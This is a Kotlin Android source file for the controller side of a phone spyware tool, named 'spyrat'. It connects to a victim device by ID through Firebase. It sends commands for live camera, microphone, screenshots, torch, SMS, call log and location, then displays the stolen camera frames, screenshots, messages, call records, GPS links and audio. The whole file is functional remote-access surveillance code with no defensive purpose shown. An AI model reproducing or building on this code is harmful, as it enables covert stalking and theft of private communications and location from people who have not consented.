package com.venice.spyrat

import android.graphics.BitmapFactory
import android.graphics.Color
import android.media.MediaPlayer
import android.os.Bundle
import android.util.Base64
import android.view.ViewGroup
import android.widget.Button
import android.widget.EditText
import android.widget.ImageView
import android.widget.LinearLayout
import android.widget.ScrollView
import android.widget.TextView
import androidx.appcompat.app.AppCompatActivity
import com.google.firebase.database.ChildEventListener
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import java.net.URL

class ControllerActivity : AppCompatActivity() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private lateinit var log: TextView
    private lateinit var camView: ImageView
    private lateinit var screenView: ImageView
    private var target = ""
    private var audioOn = false
    private var lastAudio = -1L
    private val db get() = FirebaseDatabase.getInstance().reference

    private fun dp(v: Int) = (v * resources.displayMetrics.density).toInt()

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this)
        root.orientation = LinearLayout.VERTICAL
        root.setPadding(dp(12), dp(12), dp(12), dp(12))
        val scroll = ScrollView(this)
        scroll.addView(root)
        setContentView(scroll)

        val field = EditText(this)
        field.hint = "paste target device ID"
        field.setText(Prefs.target(this))
        root.addView(field)

        addButton(root, "Connect") {
            val t = field.text.toString().trim()
            if (t.isNotEmpty()) { Prefs.setTarget(this, t); target = t; attach() }
        }

        log = TextView(this)
        log.setTextColor(Color.parseColor("#99AABB"))
        log.textSize = 12f
        root.addView(log)

        camView = ImageView(this)
        camView.setBackgroundColor(Color.parseColor("#111111"))
        camView.scaleType = ImageView.ScaleType.FIT_CENTER
        root.addView(camView, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(200)))

        screenView = ImageView(this)
        screenView.setBackgroundColor(Color.parseColor("#111111"))
        screenView.scaleType = ImageView.ScaleType.FIT_CENTER
        root.addView(screenView, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(200)))

        row(root, listOf("Torch ON" to "torch_on", "Torch OFF" to "torch_off"))
        row(root, listOf("Cam live" to "cam_start", "Cam stop" to "cam_stop", "Flip" to "cam_switch"))
        row(root, listOf("Screenshot" to "shot"))
        row(root, listOf("Mic ON" to "mic_start", "Mic OFF" to "mic_stop"))
        row(root, listOf("Messages" to "sms", "Call log" to "calls", "Location" to "loc"))

        if (Prefs.target(this).isNotEmpty()) { target = Prefs.target(this); attach() }
    }

    private fun addButton(parent: LinearLayout, label: String, action: () -> Unit) {
        val b = Button(this)
        b.text = label
        b.isAllCaps = false
        b.setOnClickListener { action() }
        parent.addView(b, LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT))
    }

    private fun row(parent: LinearLayout, items: List<Pair<String, String>>) {
        val r = LinearLayout(this)
        r.orientation = LinearLayout.HORIZONTAL
        for ((label, cmd) in items) {
            val b = Button(this)
            b.text = label
            b.isAllCaps = false
            b.setOnClickListener { send(cmd) }
            r.addView(b, LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f))
        }
        parent.addView(r)
    }

    private fun send(cmd: String) {
        if (target.isEmpty()) { log.text = "Connect first."; return }
        if (cmd == "mic_start") { lastAudio = -1L; audioOn = true }
        if (cmd == "mic_stop") audioOn = false
        val ref = db.child("devices").child(target).child("cmds").push()
        ref.setValue(mapOf("type" to cmd, "arg" to if (cmd == "cam_start") "back" else "",
            "ts" to System.currentTimeMillis()))
        ref.key?.let { k ->
            db.child("devices").child(target).child("results").child(k).get()
                .addOnSuccessListener { s ->
                    if (s.exists()) log.text = "$cmd -> ${s.child("data").value}"
                }
        }
    }

    private fun attach() {
        val root = db.child("devices").child(target)
        log.text = "connected to $target"

        root.child("info").get().addOnSuccessListener {
            log.text = "${it.child("name").value} / Android ${it.child("android").value} / battery ${it.child("battery").value}%"
        }

        root.child("cam").addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(s: DataSnapshot) {
                val b64 = s.child("f").getValue(String::class.java) ?: return
                scope.launch {
                    val bmp = withContext(Dispatchers.Default) {
                        try {
                            val by = Base64.decode(b64, Base64.DEFAULT)
                            BitmapFactory.decodeByteArray(by, 0, by.size)
                        } catch (_: Exception) { null }
                    }
                    withContext(Dispatchers.Main) { if (bmp != null) camView.setImageBitmap(bmp) }
                }
            }
            override fun onCancelled(e: DatabaseError) {}
        })

        root.child("screen").addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(s: DataSnapshot) {
                val url = s.child("url").getValue(String::class.java) ?: return
                scope.launch {
                    val bmp = withContext(Dispatchers.IO) {
                        try {
                            val by = URL(url).openStream().readBytes()
                            BitmapFactory.decodeByteArray(by, 0, by.size)
                        } catch (_: Exception) { null }
                    }
                    withContext(Dispatchers.Main) { if (bmp != null) screenView.setImageBitmap(bmp) }
                }
            }
            override fun onCancelled(e: DatabaseError) {}
        })

        root.child("sms").addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(s: DataSnapshot) {
                val sb = StringBuilder()
                for (c in s.children) {
                    sb.append(c.child("addr").value).append(": ")
                        .append(c.child("body").value).append("\n\n")
                }
                if (sb.isNotEmpty()) log.text = sb.toString()
            }
            override fun onCancelled(e: DatabaseError) {}
        })

        root.child("calls").addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(s: DataSnapshot) {
                val sb = StringBuilder()
                for (c in s.children) sb.append(c.child("num").value).append("  ")
                    .append(c.child("dur").value).append("s\n")
                if (sb.isNotEmpty()) log.text = sb.toString()
            }
            override fun onCancelled(e: DatabaseError) {}
        })

        root.child("loc").addValueEventListener(object : com.google.firebase.database.ValueEventListener {
            override fun onDataChange(s: DataSnapshot) {
                val la = s.child("lat").value ?: return
                val lo = s.child("lon").value ?: return
                log.text = "https://maps.google.com/?q=$la,$lo"
            }
            override fun onCancelled(e: DatabaseError) {}
        })

        root.child("audio").addChildEventListener(object : ChildEventListener {
            override fun onChildAdded(s: DataSnapshot, p: String?) {
                val seq = s.key?.toLongOrNull() ?: return
                if (!audioOn || seq <= lastAudio) return
                lastAudio = seq
                val url = s.child("url").getValue(String::class.java) ?: return
                scope.launch {
                    try {
                        val mp = MediaPlayer()
                        mp.setDataSource(url)
                        mp.prepare()
                        mp.start()
                    } catch (_: Exception) {}
                }
            }
            override fun onChildChanged(s: DataSnapshot, p: String?) {}
            override fun onChildRemoved(s: DataSnapshot) {}
            override fun onChildMoved(s: DataSnapshot, p: String?) {}
            override fun onCancelled(e: DatabaseError) {}
        })
    }
}
